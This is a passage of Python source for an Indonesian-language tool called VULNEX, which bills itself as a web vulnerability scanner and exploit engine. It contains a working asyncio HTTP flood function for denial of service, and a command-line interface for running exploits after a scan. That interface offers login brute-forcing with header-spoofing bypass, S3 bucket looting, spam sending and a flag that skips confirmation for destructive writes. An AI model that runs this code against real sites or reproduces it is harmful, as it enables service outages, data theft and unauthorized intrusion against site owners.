<h2>Tes per modul</h2><table><tbody>{mods}</tbody></table>
<footer>Dibuat oleh VULNEX v{VERSION} · hasil uji otomatis, verifikasi manual disarankan untuk temuan <i>suspected</i>.</footer>
</div></body></html>"""
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(html_doc)


def http_flood(url, seconds=10, concurrency=100, mode="get"):
    p = urlparse(url)
    host = p.hostname
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    use_ssl = p.scheme == "https"
    stats = {"sent": 0, "ok": 0, "err": 0, "bytes": 0}

    async def worker(stop_evt):
        ctx = None
        if use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        while not stop_evt.is_set():
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(host, port, ssl=ctx, server_hostname=host if use_ssl else None),
                    timeout=5,
                )
                writer.write(
                    (f"{mode.upper()} {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {__import__('core').UA}\r\n"
                     f"Accept: */*\r\nConnection: keep-alive\r\n\r\n").encode()
                )
                await asyncio.wait_for(writer.drain(), timeout=5)
                data = await asyncio.wait_for(reader.read(4096), timeout=5)
                stats["sent"] += 1
                stats["bytes"] += len(data)
                if data.startswith(b"HTTP/"):
                    stats["ok"] += 1
                writer.close()
            except Exception:
                stats["err"] += 1
            await asyncio.sleep(0.01)

    async def main():
        stop = asyncio.Event()
        tasks = [asyncio.create_task(worker(stop)) for _ in range(concurrency)]
        t0 = time.time()
        last = 0
        while time.time() - t0 < seconds:
            await asyncio.sleep(1)
            delta = stats["sent"] - last
            last = stats["sent"]
            console.print(
                f"[cyan]{time.time() - t0:.0f}s[/cyan] | [green]req:[/green] {stats['sent']} | "
                f"[green]rps:[/green] {delta}/s | [green]ok:[/green] {stats['ok']} | "
                f"[red]err:[/red] {stats['err']} | [cyan]byte:[/cyan] {stats['bytes']}"
            )
        stop.set()
        await asyncio.gather(*tasks, return_exceptions=True)
        return stats

    return asyncio.run(main())


def parse_args(argv=None):
    ap = argparse.ArgumentParser(prog="vulnex", description="VULNEX — web vulnerability scanner + exploit engine")
    ap.add_argument("-V", "--version", action="version", version=f"VULNEX v{VERSION}")
    ap.add_argument("--guides", action="store_true", help="Tampilkan panduan eksploitasi detail (default: tabel ringkas)")
    ap.add_argument("--oob", action="store_true", help="Aktifkan OOB callback (interactsh) untuk blind SSRF/XXE/XSS")
    ap.add_argument("--oob-server", default="https://oast.fun", metavar="URL", help="Server interactsh (default oast.fun)")
    ap.add_argument("--oob-wait", type=int, default=20, metavar="DETIK", help="Lama menunggu callback OOB")
    ap.add_argument("--profile", default="generic", metavar="NAMA",
                    help="Profil wordlist: generic|school-id|ecommerce|saas|api-heavy|all")
    ap.add_argument("--modules", default=None, metavar="A,B",
                    help="Jalankan hanya modul terpilih (lihat --list-modules)")
    ap.add_argument("--list-modules", action="store_true", help="Tampilkan daftar modul lalu keluar")
    ap.add_argument("--no-race", dest="race", action="store_false", help="Lewati uji race condition")
    ap.add_argument("--no-cache", dest="cache", action="store_false", help="Lewati uji cache")
    ap.add_argument("--no-cve", dest="cve", action="store_false", help="Lewati lookup CVE")
    ap.add_argument("--no-upload-cleanup", dest="upload_cleanup", action="store_false",
                    help="Jangan coba hapus file upload setelah uji (default: coba hapus)")
    ap.add_argument("--smuggle", action="store_true",
                    help="Uji HTTP request smuggling (mengirim request malformed; default OFF)")
    ap.add_argument("url", nargs="?", help="Target URL, contoh: https://example.com")
    ap.add_argument("-t", "--threads", type=int, default=40, help="Jumlah thread (default 40)")
    ap.add_argument("-T", "--timeout", type=int, default=10, help="Timeout per request (default 10s)")
    ap.add_argument("--dir-limit", type=int, default=350, help="Batas wordlist directory")
    ap.add_argument("--no-ports", dest="ports", action="store_false", help="Lewati port scan")
    ap.add_argument("--no-dirs", dest="dirs", action="store_false", help="Lewati directory bruteforce")
    ap.add_argument("--no-sensitive", dest="sensitive", action="store_false", help="Lewati sensitive file scan")
    ap.add_argument("--no-vuln", dest="vuln", action="store_false", help="Lewati vuln checks")
    ap.add_argument("--only-vuln", action="store_true", help="Hanya vuln checks")
    ap.add_argument("--safe", action="store_true", help="Mode read-only:lewati semua tes tulis (PUT/POST mutator/S3 upload)")
    ap.add_argument("-q", "--quiet", action="store_true", help="Output ringkas (tanpa live dashboard)")
    ap.add_argument("--flood", type=int, default=0, metavar="DETIK", help="Setelah scan, HTTP flood N detik")
    ap.add_argument("-c", "--concurrency", type=int, default=100, help="Concurrency flood (default 100)")
    ap.add_argument("--method", default="GET", choices=["GET", "POST", "HEAD"], help="Method flood")
    ap.add_argument("--exploit-limit", type=int, default=10, help="Maksimal panel panduan eksploit")
    ap.add_argument("--brute", action="store_true", help="Aktifkan brute-force login (default OFF)")
    ap.add_argument("--brute-size", type=int, default=800, help="Batas tebakan brute per user")
    ap.add_argument("--enum-limit", type=int, default=500, help="Batas scan enumerasi kunci ID")
    ap.add_argument("--exploit", default=None, metavar="PILIHAN",
                    help="Jalankan exploit setelah scan: 'all' | nomor/koma (1,3) | substring judul (mis 'S3,key'")
    ap.add_argument("--exploit-menu", action="store_true", help="Tampilkan menu interaktif exploit setelah scan")
    ap.add_argument("--loot-full", action="store_true", help="Exploit S3: ikut unduh semua objek")
    ap.add_argument("--loot-limit", type=int, default=1000, help="Batas sweep/brute exploit")
    ap.add_argument("--loot-n", type=int, default=5, help="Jumlah kiriman untuk exploit spam")
    ap.add_argument("--yes", action="store_true", help="Lewati konfirmasi exploit mode tulis")
    ap.add_argument("--header", action="append", default=[], metavar="K:V",
                    help="Header tambahan (ulang untuk banyak), mis -H 'X-Api-Key: abc'")
    ap.add_argument("-H", "--header-short", action="append", default=[], metavar="K:V", dest="header_short")
    ap.add_argument("--cookie", default=None, metavar="COOKIE", help="Cookie header penuh")
    ap.add_argument("--token", default=None, metavar="JWT", help="Bearer token (atau baca .workdir/token.txt)")
    ap.add_argument("--token-admin", default=None, metavar="JWT", help="Token kedua (admin) untuk diff BOLA/BAC")
    ap.add_argument("--proxy", default=None, metavar="URL", help="Proxy (mis http://127.0.0.1:8080 / socks5://..)")
    ap.add_argument("--rate", type=float, default=0.0, metavar="DETIK", help="Delay global antar request + jitter")
    ap.add_argument("--jitter", type=float, default=0.0, metavar="DETIK", help="Jitter acak untuk --rate")
    args = ap.parse_args(argv)
    if args.only_vuln:
        args.ports = False
        args.dirs = False
        args.sensitive = False
    return args


def _print_exploit_result(res):
    """Ringkas hasil exploit supaya tidak 'diam saja' setelah dijalankan."""
    if res is None:
        console.print("[yellow]hasil:[/yellow] tidak ada data (endpoint menolak/tidak cocok)")
        return
    if isinstance(res, tuple) and len(res) == 2:
        console.print(f"[green]hasil:[/green] kredensial valid -> {res[0]}:{res[1]}")
        return
    if isinstance(res, dict):
        if res.get("reason"):
            console.print(f"[yellow]hasil:[/yellow] gagal — {res['reason'][0] if res['reason'] else '-'}")
            return
        parts = []
        for k in ("keys", "records", "accepted", "entries", "hit", "user", "methods", "valid"):
            if k in res and res[k] not in (None, [], 0, False):
                v = res[k]
                parts.append(f"{k}={v if not isinstance(v, list) else len(v)}")
        if res.get("file"):
            parts.append(f"file={res['file']}")
        console.print("[green]hasil:[/green] " + (" · ".join(parts) if parts else "selesai"))
        return
    console.print(f"[green]hasil:[/green] {res}")


def exploit_flow(url, opts):
    menu = exploit_mod.build_menu(merge_findings())
    if not menu:
        console.print("[dim]Tidak ada temuan dengan exploit siap pakai.[/dim]")
        return
    sel = getattr(opts, "exploit", None)
    tty = sys.stdin.isatty()
    interactive = (getattr(opts, "exploit_menu", False) and tty) or (sel is None and not getattr(opts, "quiet", False) and tty)
    if not sel and not interactive:
        return
    if interactive and not sel:
        tbl = Table(box=box.SIMPLE, title="[bold]MENU EXPLOIT[/bold]")
        tbl.add_column("#", width=3); tbl.add_column("SEV", width=9)
        tbl.add_column("Temuan", max_width=40); tbl.add_column("Mode", width=16)
        tbl.add_column("Fungsi", max_width=28); tbl.add_column("Path", max_width=30, overflow="fold")
        for n, f, fn, mode, desc in menu:
            tbl.add_row(str(n), Text(f["sev"], style=SEV_COLOR.get(f["sev"], "white")),
                        f["title"], mode, desc, f.get("path", ""))
        console.print(tbl)
        try:
            sel = console.input("[cyan]pilih nomor (koma, 'all', atau kosong untuk lewat):[/cyan] ").strip()
        except (EOFError, KeyboardInterrupt):
            console.print("[dim]stdin tidak interaktif — lewati exploit.[/dim]")
            return
        if not sel:
            return
    ctx = {"root": url.split("?")[0].rstrip("/"), "session": make_session(timeout=opts.timeout),
           "timeout": opts.timeout}
    picks = []
    if sel.strip().lower() == "all":
        picks = menu
    else:
        for token in [t.strip() for t in sel.split(",") if t.strip()]:
            if token.isdigit() and 1 <= int(token) <= len(menu):
                picks.append(menu[int(token) - 1])
            else:
                for n, f, fn, mode, desc in menu:
                    if token.lower() in f["title"].lower():
                        picks.append((n, f, fn, mode, desc))
                        break
    if not picks:
        console.print("[red]Pilihan tidak cocok dengan menu.[/red]")
        return
    for n, f, fn, mode, desc in picks:
        if mode == "write" and not getattr(opts, "yes", False):
            if not sys.stdin.isatty():
                console.print(f"[yellow]dilewati[/yellow] '{desc}' (mode tulis butuh konfirmasi — pakai --yes)")
                continue
            try:
                ans = console.input(f"[yellow]'{desc}' menulis data target — jalankan? (y/N):[/yellow] ").strip().lower()
            except (EOFError, KeyboardInterrupt):
                ans = ""
            if ans != "y":
                console.print("[dim]dilewati[/dim]")
                continue
        console.print(f"[bold]-> exploit #{n}[/bold] {desc} ({f['title']})")
        try:
            res = exploit_mod.run(ctx, f, fn, {"loot_full": opts.loot_full,
                                               "loot_limit": opts.loot_limit,
                                               "loot_n": opts.loot_n})
            _print_exploit_result(res)
        except Exception as e:
            console.print(f"[red]exploit gagal: {e}[/red]")
    console.print(f"[green]Loot:[/green] .workdir/loot/{url.split('//')[-1].split('/')[0].replace(':', '_')}/")


def main():
    args = parse_args()
    if getattr(args, "list_modules", False):
        tbl = Table(box=box.SIMPLE_HEAD, header_style="bold cyan", title="[bold]MODUL VULNEX[/bold]")
        tbl.add_column("modul", style="cyan"); tbl.add_column("keterangan")
        desc = {
            "subdomain": "enumerasi subdomain + wildcard DNS + takeover",
            "ports": "port scan + banner + service probe",
            "dirs": "directory bruteforce (filter soft-404)",
            "sensitive": "file sensitif + backup",
            "crawl": "crawler + param miner + OpenAPI + sitemap",
            "inj": "SQLi/XSS/LFI/SSTI/CMDi/SSRF/XXE/NoSQL/upload",
            "misconfig": "redirect/CORS/CRLF/methods/clickjacking",
            "api": "discovery API + PII + mutator publik",
            "abuse": "XFF bypass + timing enum",
            "authz": "matriks otorisasi + alt-auth + BOLA",
            "framework": "Next.js CVE + header override + IP trust",
            "adaptive": "profil stack + key probe",
            "enum": "enumerasi kunci ID",
            "s3": "bucket anonim (list/upload/delete)",
            "wp": "WordPress/xmlrpc/wp-json",
            "crypto": "TLS, cipher, sertifikat, hash klien",
            "race": "race condition / limit overrun",
            "cache": "cache deception / poisoning",
            "cve": "lookup CVE dari versi terdeteksi",
            "oob": "blind SSRF/XXE/XSS via interactsh",
            "brute": "brute-force login (XFF rotation)",
        }
        for m in ALL_MODULES:
            tbl.add_row(m, desc.get(m, ""))
        console.print(tbl)
        console.print("[dim]pakai: vulnex <url> --modules inj,authz,crypto[/dim]")
        return
    if not args.url:
        args.url = console.input("[bold cyan]Target URL[/bold cyan]: ").strip()
        if not args.url:
            console.print("[red]Target wajib[/red]")
            sys.exit(1)
    url = normalize_url(args.url)
    SHOW_GUIDES["on"] = bool(getattr(args, "guides", False))
    console.print(banner(url, args))
    final_url, elapsed = run_scan(url, args)
    print_summary(final_url, elapsed)
    jpath, mpath, hpath, spath = save_report(final_url, {"duration": elapsed, "threads": args.threads})
    footer(final_url, jpath, mpath, hpath, spath)
    exploit_flow(final_url, args)

    if args.flood:
        console.print(Panel.fit(
            f"[bold red]HTTP FLOOD[/bold red] — {args.method} x {args.concurrency} koneksi selama {args.flood}s",
            border_style="red",
        ))
        stats = http_flood(final_url, seconds=args.flood, concurrency=args.concurrency, mode=args.method)
        console.print(
            f"[green]Selesai:[/green] {stats['sent']} request | {stats['ok']} ok | "
            f"{stats['err']} error | {stats['bytes']} byte"
        )

    if severity_counts(merged=True)["CRITICAL"] + severity_counts(merged=True)["HIGH"]:
        sys.exit(2)


if __name__ == "__main__":
    main()